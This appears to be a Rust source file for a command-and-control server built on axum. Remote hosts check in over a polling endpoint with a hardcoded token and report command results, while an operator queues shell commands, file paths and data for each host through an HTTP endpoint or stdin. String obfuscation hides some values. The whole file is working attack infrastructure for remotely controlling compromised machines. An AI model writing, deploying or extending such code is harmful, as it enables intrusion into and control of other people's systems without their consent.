use axum::{extract::{Query, State}, routing::{get, post}, Json, Router};
use obfstr::obfstr as s;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::HashMap;
use std::env;
use std::sync::Arc;
use std::time::Duration;
use tokio::io::AsyncBufReadExt;
use tokio::sync::{broadcast, Mutex, Notify};

#[derive(Clone)]
struct App {
    hosts: Arc<Mutex<HashMap<String, HostEntry>>>,
    last_result: Arc<Mutex<HashMap<String, Value>>>,
}

struct HostEntry {
    tx: broadcast::Sender<Value>,
    notify: Arc<Notify>,
}

#[derive(Deserialize)]
struct PollReq {
    token: String,
    host: String,
    os: String,
    result: Option<Value>,
}

#[derive(Serialize)]
struct PollResp {
    op: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    cmd: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    target: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    data: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    path: Option<String>,
}

#[derive(Deserialize)]
struct CmdReq {
    id: String,
    op: String,
    cmd: Option<String>,
    target: Option<String>,
    data: Option<String>,
    path: Option<String>,
}

#[derive(Deserialize)]
struct ResultQuery {
    id: String,
}

async fn poll(State(app): State<App>, Json(req): Json<PollReq>) -> Json<PollResp> {
    if req.token != s!("a8f3k2m9x7q1TESTTOKEN") {
        return Json(PollResp { op: s!("NONE").into(), cmd: None, target: None, data: None, path: None });
    }
    let id = format!("{}|{}", req.host, req.os);
    if let Some(r) = &req.result {
        println!("[{}] {}", id, r);
        app.last_result.lock().await.insert(id.clone(), r.clone());
    }
    let notify = {
        let mut g = app.hosts.lock().await;
        let is_new = !g.contains_key(&id);
        let e = g.entry(id.clone()).or_insert_with(|| {
            let (tx, _) = broadcast::channel::<Value>(32);
            HostEntry { tx, notify: Arc::new(Notify::new()) }
        });
        if is_new {
            println!("[{}] registered", id);
        }
        e.notify.clone()
    };
    let mut rx = {
        let g = app.hosts.lock().await;
        g.get(&id).unwrap().tx.subscribe()
    };
    let _ = tokio::time::timeout(Duration::from_secs(30), notify.notified()).await;
    match rx.try_recv() {
        Ok(Value::Object(m)) => Json(PollResp {
            op: m.get("op").and_then(|v| v.as_str()).unwrap_or("NONE").to_string(),
            cmd: m.get("cmd").and_then(|v| v.as_str()).map(|x| x.to_string()),
            target: m.get("target").and_then(|v| v.as_str()).map(|x| x.to_string()),
            data: m.get("data").and_then(|v| v.as_str()).map(|x| x.to_string()),
            path: m.get("path").and_then(|v| v.as_str()).map(|x| x.to_string()),
        }),
        _ => Json(PollResp { op: s!("NONE").into(), cmd: None, target: None, data: None, path: None }),
    }
}

async fn cmd(State(app): State<App>, Json(req): Json<CmdReq>) -> Json<Value> {
    println!("[cmd] id={} op={} cmd={:?} path={:?}", req.id, req.op, req.cmd, req.path);
    let g = app.hosts.lock().await;
    if let Some(e) = g.get(&req.id) {
        let v = serde_json::json!({
            "op": req.op, "cmd": req.cmd, "target": req.target,
            "data": req.data, "path": req.path
        });
        let _ = e.tx.send(v);
        e.notify.notify_waiters();
        Json(serde_json::json!({"ok": true}))
    } else {
        Json(serde_json::json!({"ok": false, "err": "no such host"}))
    }
}

async fn result(State(app): State<App>, Query(q): Query<ResultQuery>) -> Json<Value> {
    let g = app.last_result.lock().await;
    match g.get(&q.id) {
        Some(v) => Json(serde_json::json!({"ok": true, "result": v})),
        None => Json(serde_json::json!({"ok": false, "err": "no result yet"})),
    }
}

#[tokio::main]
async fn main() -> std::io::Result<()> {
    let app = App {
        hosts: Arc::new(Mutex::new(HashMap::new())),
        last_result: Arc::new(Mutex::new(HashMap::new())),
    };
    let app2 = app.clone();
    tokio::spawn(async move {
        let mut lines = tokio::io::BufReader::new(tokio::io::stdin()).lines();
        while let Ok(Some(line)) = lines.next_line().await {
            let parts: Vec<&str> = line.splitn(2, ' ').collect();
            if parts.len() < 2 { continue; }
            let (id, payload) = (parts[0], parts[1]);
            let g = app2.hosts.lock().await;
            if let Some(e) = g.get(id) {
                if let Ok(v) = serde_json::from_str::<Value>(payload) {
                    let _ = e.tx.send(v);
                    e.notify.notify_waiters();
                }
            }
        }
    });
    let router = Router::new()
        .route("/api/v1/poll", post(poll))
        .route("/api/v1/cmd", post(cmd))
        .route("/api/v1/result", get(result))
        .with_state(app);
    let port: u16 = env::var("PORT").unwrap_or_else(|_| "8080".into()).parse().unwrap_or(8080);
    let listener = tokio::net::TcpListener::bind(("0.0.0.0", port)).await?;
    axum::serve(listener, router).await?;
    Ok(())
}
